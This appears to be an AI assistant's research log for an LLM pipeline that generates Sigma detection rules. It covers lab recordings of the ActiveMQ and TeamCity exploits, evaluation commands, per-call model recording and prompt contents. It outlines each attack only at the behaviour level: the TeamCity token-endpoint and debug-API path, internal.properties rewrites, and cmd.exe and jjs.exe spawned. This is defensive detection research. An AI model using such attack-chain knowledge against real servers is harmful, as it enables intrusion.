  starts `conhost.exe` (650514), `cmd.exe` (650549) and `jjs.exe` (650570); `jjs.exe` starts `cmd.exe` (650954),
  which gets a `conhost.exe` (650968).
- **143 attack events, 97 counted;** the 46 of `conhost.exe` are listed and not counted.

  | kind | counted | by |
  |---|---|---|
  | process start (1) | 4 | `cmd.exe` 3, `jjs.exe` 1 |
  | network connection (3) | 1 | `jjs.exe`, outgoing |
  | process end (5) | 2 | `cmd.exe` |
  | image load (7) | 76 | `cmd.exe` 34, `jjs.exe` 42 |
  | process access (10) | 6 | `cmd.exe` 2, `jjs.exe` 4 |
  | file creation (11) | 1 | `jjs.exe` |
  | registry (12, 13) | 7 | `cmd.exe` 6, `jjs.exe` 1 |

  By program: `cmd.exe` 47, `jjs.exe` 50. First counted 650505, last 651486.
- **The check** (00:24:43 to 00:24:47): the server starts no process in it. Nothing of it is counted.
- **The server's other descendants:** 82 processes, 2,075 events. Not attack events.
- **The entry process's own events inside the window: 27, shown, never counted** (kinds ad hoc):
  - 7 connections the server accepts on its port;
  - 17 file creations: its settings file `internal.properties` twice (00:29:56 and 00:30:25; the user's note calls
    them the change and its restoration), and 15 files and folders of pages it compiled;
  - 2 process accesses on `cmd.exe`, 1 registry event.
- **Process ends** (ad hoc): the first `cmd.exe` ends at 00:31:37. `jjs.exe` and the last `cmd.exe` have no end
  event before the recording stops at 00:49:19. `jjs.exe` makes one outgoing connection (651224).

**What it shows before any rule.**
- `[DISCLOSE]` **The programs after the entry are those of the second ActiveMQ recording:** `cmd.exe` 3, `jjs.exe`
  1, `conhost.exe` 2, in the same order. One attack tool delivered both attacks with the same payload. Recordings
  made with one tool are not independent in what follows the entry process. What differs between them is the entry
  process and what the application itself does.
- **Here what the application itself does is the exploit's own trace:** the settings file written twice and the
  connections accepted. By the fixed definition these are the entry process's own events and cannot make a rule
  "caught". Open point 1 of the entry above (a second count, "matched at the entry") matters more here than on
  ActiveMQ, and is still the user's to fix before rules run.

**Not read by the tool:** the Security and PowerShell logs (it reads the Sysmon export only) and the application's
three log files.

**The run, fixed now for when the split is fixed** (development: now; test: once, after the freeze):
- Three generations from the report through the harness, web search off, `main` at a named commit, the report's page
  saved; manifest `eval/r14/teamcity_manifest.jsonl`, case `r14-teamcity-cve-2023-42793`.
- `eval/attack_on_recording.py` with the entry and the window above, `--baseline` the user's `BASE-00` Sysmon
  export, `--pack`. No `--expert`: there is no corpus case.
- Measures as the protocol fixes them. A rule's matches on the entry process's own events and on other events are
  shown apart and listed.

**Open, for the user:**
1. **Development or test** for this recording, before anything is generated.
2. **The entry process's own events** as a second count (open since the entry above).
3. **The baseline** is shorter than this recording and has no TeamCity running, so it says nothing about a rule on
   TeamCity's own behaviour. The 50 minutes of the server's ordinary running in this recording do: a rule's matches
   there are listed as other events.
4. **The Sysmon log's size:** export right after the attack or give the log more room, and note the times of the
   clearing and of the export.

## 2026-11-15 (evening) — R14, TeamCity is development (the user: "I want to generate the rules from the R7 post now"); the report's page saved and the manifest written before any generation; the run waits for the Spark

**The split, fixed by the user before any generation.** The user asked what development and test mean; told: on a
development recording the rules run now and are read rule by rule, and their failures may suggest changes; a test
recording is not touched by a generated rule until the pipeline is frozen, then once; a recording used for
development can never be a test recording. The user's answer: rules from the Rapid7 post now. **TeamCity is a
development recording.**
- The user's local list had proposed it as test. With TeamCity development, that list's alternation no longer holds
  as written.
- By the protocol's default (the order the new attacks are recorded: development, test, development, ...), the next
  new attack recorded is **test**. The user may fix another split before that attack's first generation. Open.

**The report's page, saved once** (`eval/snapshots/eea3a78001bbfa1e.html`, the harness's name for the URL; not in git,
as every snapshot):
- `https://www.rapid7.com/blog/post/ra-cve-2023-42793-analysis/`, status 200, 555,561 bytes. The pipeline's own
  reader gives 31,627 characters of text.
- Rapid7's `robots.txt` read before the page (status 200 for the pipeline's agent): it disallows `/impartner.html` and
  some query-string URLs only; the post is allowed. (The slip of 2026-11-12, a page fetched before its robots check,
  is not repeated.)
- The page links no code. Its one GitHub link is an image. The PoC stage is served from saved snapshots only, so it
  gets nothing, as for ActiveMQ. Images are not read on `main` (Change 56 is unmerged).
- The report was not read for what it names before the generations; that reading comes with the result.

**The manifest:** `eval/r14/teamcity_manifest.jsonl`, one case `r14-teamcity-cve-2023-42793`, outside
`eval/manifest*.jsonl` like ActiveMQ's (the frozen-corpus test checks every file of that pattern). The harness needs a
rule to score against: "Shell Process Spawned by Java.EXE", as for ActiveMQ. Its scores are not used. That rule is
also in Hayabusa's pack, the reference here; no `--expert` run (entry above). The harness's loader reads the case:
1 case, 31,627 characters.

**The run, as the entry above fixed it, with its commands** (local script; it stops if the tunnel does not answer or
another model is loaded on the Spark, and checks again before each generation; one request at a time):
1. `eval/preflight.py`.
2. Three generations, one after another: `eval/run_resilient.py -- --manifest eval/r14/teamcity_manifest.jsonl
   --no-web-enrich --arm r14_teamcity_gen{1,2,3} --out eval/results/r14_teamcity_gen{1,2,3}.jsonl`; `main` at the
   commit the run's log names.
   - The pipeline's code (`backend/`) is the same as for the six ActiveMQ generations: unchanged since `7aec975`
     (2026-11-12), which `4c8d3de` holds. The harness's one change since (`87db2a4`) is an option this run does not
     use.
3. `eval/attack_on_recording.py` with the entry process and window of the entry above, `--baseline` the user's
   `BASE-00` Sysmon export, `--rows` the three generations, `--case r14-teamcity-cve-2023-42793`, `--pack`; local
   result `EVTX Examples/results/r14-teamcity-gens-2026-11-15.jsonl`.

**Open, for the user:** the split of the next new attack (test by the default); and, still, the entry process's own
events as a second count. Until that is fixed, a rule's matches on them are shown beside "caught", never added to it.

## 2026-11-23 — Every step kept in the run file (the user: "I want to show every step done my AI assistant like each output made by the assistant"): the PoC step's notes and what the pipeline retrieved, tests first; fresh runs for both attacks; new recordings by the user

**Why.** For the talk Dr. Simon asked for (meeting 2026-11-16) the user will write their own rules for both attacks,
then show the assistant's rules with every step it took, compare the two, and show live which rules fire in Hayabusa
on the VM. A run row kept the output of every model step but one: of the PoC step only the count of code pieces
(`poc_snippets_found`, 22 in R14.3's ActiveMQ rows), not its notes (the behaviours it read in the code, the attack
flow), which the later steps are given. It kept nothing of what the pipeline looked up and showed the model.

**The change** (`eval/run_eval.py`; tests first, `tests/test_every_step_record.py`, 6 tests, 4 failed before it):
- `DIAGNOSIS_FIELDS` adds `poc_behavioral_indicators` and `poc_attack_flow`, which the pipeline already returned.
- Each row gets `retrieved`: the similar Sigma rules and Sysmon notes the rule writer is shown and the ATT&CK
  techniques the analysis is shown, as the pipeline returns them; empty lists when none.
- Still not kept: the log-source taxonomy and CWE text the rule writer is also shown (the pipeline does not return
  them; keeping them would change `backend/`), the report's text after cleaning (rebuilt offline from the saved
  snapshot), and the raw text of each model answer (what the steps parse from it is kept).
- Measurement only: `backend/` is unchanged, and so are the rules. Suite: 1,381 pass.
- Rows saved before today have neither field.

**Fresh runs for both attacks** (the user today: "I want to re do everything, re run the attacks, get the logs and
everything, and I want fresh runs for both attacks"). As the TeamCity run of 2026-11-15 fixed it: a local script,
`eval/preflight.py` first; it stops if the tunnel does not answer or another model is loaded on the Spark, and checks
again before each generation; one request at a time.
- TeamCity: `eval/run_resilient.py -- --manifest eval/r14/teamcity_manifest.jsonl --no-web-enrich --arm
  r14_teamcity_gen{1,2,3} --out eval/results/r14_teamcity_gen{1,2,3}.jsonl`, unchanged from 2026-11-15.
- ActiveMQ: the same with `eval/r14/activemq_manifest.jsonl`, `--arm r14_activemq_gen{4,5,6}`, `--out
  eval/results/r14_activemq_gen{4,5,6}.jsonl`: three more generations of R14.3's case, with every step kept.
- `main` at this entry's commit; `backend/` unchanged since `7aec975`, as for R14.3.
- **Closed until the user's rules exist.** The user writes their own rules first (from 2026-11-24). Until then the new
  rows are not shown to the user; I check only that each run is CITABLE. ActiveMQ is not fully blind: the user has seen
  R14.3's rules since 2026-11-12 (to be said in the talk); its three new generations are unseen.

**New recordings** (the user re-runs both attacks in the lab and exports the logs; my part is the reading). Each is
read before any rule runs on it, as R14.4 and TeamCity were. Both stay development recordings, `[DEMO]`, as before:
both attacks and both reports have been seen. The earlier recordings (ActiveMQ of 2026-10-23 and R14.4's, TeamCity of
2026-11-15) and their results stay as logged.

**Not fixed here:** the comparison of the user's rules with the assistant's. Its plan goes in the log before anything
is measured, once the user's rules and the new recordings exist.

## 2026-11-24 — Every model call recorded word for word, opt-in (the user: "I want to see exactly each output of each pipeline to understand the thinking of the LLM, so we can include it also in the slides"); tests first; the six fresh runs go through the web app instead of the harness

**Why.** The user wants the six fresh runs (entry of 2026-11-23) inside the web app ("I want the runs to be inside the
sigma assistant, that when I open it on my browser I am able to see the generated rules") and each step's output as
the model wrote it, for the slides. A session keeps each step's parsed output (`pipeline_metadata`) and the page shows
part of it; the model's own words were saved nowhere (telemetry keeps counts only).

**The change** (`backend/call_record.py`, three calls in `OllamaLLMClient.generate`; tests first,
`tests/test_call_record.py`, 9 tests, which could not run before it):
- Off unless `SIGMA_CALL_RECORD` names a file. Then each call to the local model appends one JSON line: time, step,
  model, temperature, the messages sent, the answer as it came back, the model's thinking if it gave any, and whether
  the call failed, was refused (Change 49) or was cut at the output limit.
- The pipeline gets the same answer either way; a record that cannot be written is reported on the console and never
  stops a call. Only the local model's client records; the Gemini clients are not used (`LLM_PROVIDER=ollama`).
- Suite: 1,390 pass.

**The six runs, through the web app**, in place of the harness runs the entry of 2026-11-23 fixed (that script was not
run); the same pipeline code:
- The app is started from `main` at this entry's commit with web search off (`OLLAMA_API_KEY` blank for this start;
  `.env` unchanged; with the key set the app searches the web, as in October) and the record on, written to
  `EVTX Examples/results/app-runs-2026-11-24/calls.jsonl` (local).
- Six requests to `/analyze_stream`, one at a time, each a new session whose only input is the link: ActiveMQ
  (`https://www.rapid7.com/blog/post/ra-cve-2023-46604-analysis/`) three times, then TeamCity
  (`https://www.rapid7.com/blog/post/ra-cve-2023-42793-analysis/`) three times. Rules first (Change 46), no analyst
  review: version 1 is the assistant's own. Before each request the Spark must have no other model loaded.
- How they differ from the harness: the page is fetched live, not served from the saved snapshot; the record is the
  session (`data/sessions.json`, local) plus the call record, not a run row.
- **Run 1 of each attack is the one the slides show step by step**, fixed here, before any run.
- **Correction to the entry of 2026-11-23:** its rows "closed until the user's own rules exist" no longer holds; the
  user will see these rules in the browser. Whether the user's own rules are written before or after is the user's
  choice; if after, the talk says so.

## 2026-11-24 — The six app runs `[DEMO]`: ActiveMQ and TeamCity three times each through the web app, web search off, every model call recorded; all six ended with rules; in all three TeamCity runs the PoC step's answer was not valid JSON, so its notes were dropped without a word

**The run** (as the entry above fixed it; code `1c4f637`): preflight passed at 21:50 UTC (tunnel, model, context
131,072 tokens, tests 1,390, smoke CITABLE). Then, one at a time (UTC, 2026-11-24): `activemq_run1` 21:50:35-21:52:04
(89 s), `activemq_run2` 78 s, `activemq_run3` 92 s, `teamcity_run1` 94 s, `teamcity_run2` 97 s, `teamcity_run3` 99 s.
- Each run made 5 model calls (PoC, attack vector, analysis, rule writing, review); none failed, was cut or was
  refused; no run was regenerated. The web step searched nothing (0 sources; the key was blank).
- Final rules (version 1): ActiveMQ 3, 3, 3; TeamCity 3, 4, 3. Sessions in the app: `b0ff858e`, `09e779db`,
  `8e788c20` (ActiveMQ), `c69676d6`, `03fa59e6`, `b408260f` (TeamCity).
- Files (local, `EVTX Examples/results/app-runs-2026-11-24/`): `calls.jsonl` (30 calls), each run's event stream
  (`<run>.sse`), `run.log`, `preflight.log`, `app.log`; `rules/<run>/rule_<n>.yml`; `steps/<run>.md` and `.json`, made
  by `extract_runs.py` (kept there). The calls are grouped by run at each PoC call, because `run.log` keeps whole
  seconds and each review ended inside its run's last second; each group was checked against its run's times.

**What the record shows** (read, not measured; no rule has run on a recording yet):
- The attack-vector step describes both attacks as the reports do: ActiveMQ, an OpenWire packet of type 31 to port
  61616, unauthenticated, CWE-502; TeamCity, a POST to the token endpoint ending in RPC2, then the debug API and
  `internal.properties`.
- **TeamCity: the PoC step's answer is not valid JSON in all three runs** (one value is a Java string concatenation
  copied from the report's code), so the app passed on none of its notes ("0 behavioral indicators") and did not say
  why. ActiveMQ's three PoC answers parse (9 notes each). A candidate defect, for the user.
- ActiveMQ: all three runs have a rule for any connection to port 61616. Rule writing names `activemq.exe` in runs 2
  and 3 (no such program runs on the lab's recordings, R14.3) and an attacker-side tool, `ActiveMQ-RCE.exe`, in run 1.
- TeamCity: no run maps T1190. The rules read a web-server log (the lab records none), any `cmd.exe` start, or
  `internal.properties`.
- In run 1 of both attacks the review lists changes (e.g. "Changed process name matching to use |startswith") that
  the rules it returned do not contain.

**Next:** the user's new recordings and own rules; the comparison plan in the log before anything is measured; the
step-by-step slides from run 1 of each attack (fixed in the entry above).

## 2026-11-26 — The prompts of run 1, read from the call record `[DEMO]`, ad hoc: what fills each prompt, and what the look-ups put in front of the model

**Why.** For the talk the user asked for slides on "exactly which prompt is used for each pipeline" (local deck,
slides 25-31). Read from the call record of the app runs of 2026-11-24 (`EVTX Examples/results/app-runs-2026-11-24/`,
local). Every prompt as it was sent is now also a text file there: `prompts/<run>/<n>_<step>.txt`, 30 files.

**What fills each prompt** (ActiveMQ run 1). A local script beside the runs, `prompt_parts.py`, matches each prompt
against its template in `backend/pipeline/prompts.py` and splits it into the template's fixed text and the filled
parts, which add up to the prompt's length; output `prompt_parts_run1.txt`. In characters:
- PoC 5,600: fixed 2,142, the report's first 5 code pieces 3,458.
- Attack vector 44,227: fixed 15,419 (with 3 invented examples), the report 20,566, step 1's notes 1,648, SigmaHQ's
  log-source tables 6,594.
- Analysis 41,493: fixed 4,922, the report 20,566, earlier answers 1,018, the 5 ATT&CK techniques looked up and the
  tables 14,987.
- Rule writing 36,271: fixed 8,526, earlier answers 5,524, looked-up material 22,221. Review 9,370: fixed 3,628,
  earlier answers 5,742. **Neither of the two gets any part of the report.**

**What the look-ups showed** (run 1 of each attack):
- TeamCity: the analysis was shown 5 ATT&CK techniques (T1056.003, T1606, T1556, T1212, T1558.004); 4 of the 8 it
  picked come from them (T1606.001 as a sub-technique). T1190 was not among them, and no TeamCity run picked it (entry
  of 2026-11-24). ActiveMQ: shown T1190, T1659, T1205.001, T1205, T1041; it picked T1190 and T1041 from them.
- TeamCity's attack-vector prompt says "No PoC behaviors extracted." where step 1's notes go (the invalid JSON of the
  entry of 2026-11-24).
- The rule writer's 3 SigmaHQ examples: for ActiveMQ, rules on SpEL, JNDIExploit and OGNL; for TeamCity, rules on WCE,
  DseditGroup and a remote-account connection. CWE: ActiveMQ 499, 696 and 691 (not 502, which its step 2 named);
  TeamCity 288, 305 and 603.

**Reading:** ad hoc, one run per attack, from a local script that is not a committed tool, so nothing here is
citable. It is a candidate for diagnosing the ATT&CK mapping: the look-up decides which techniques the model sees.
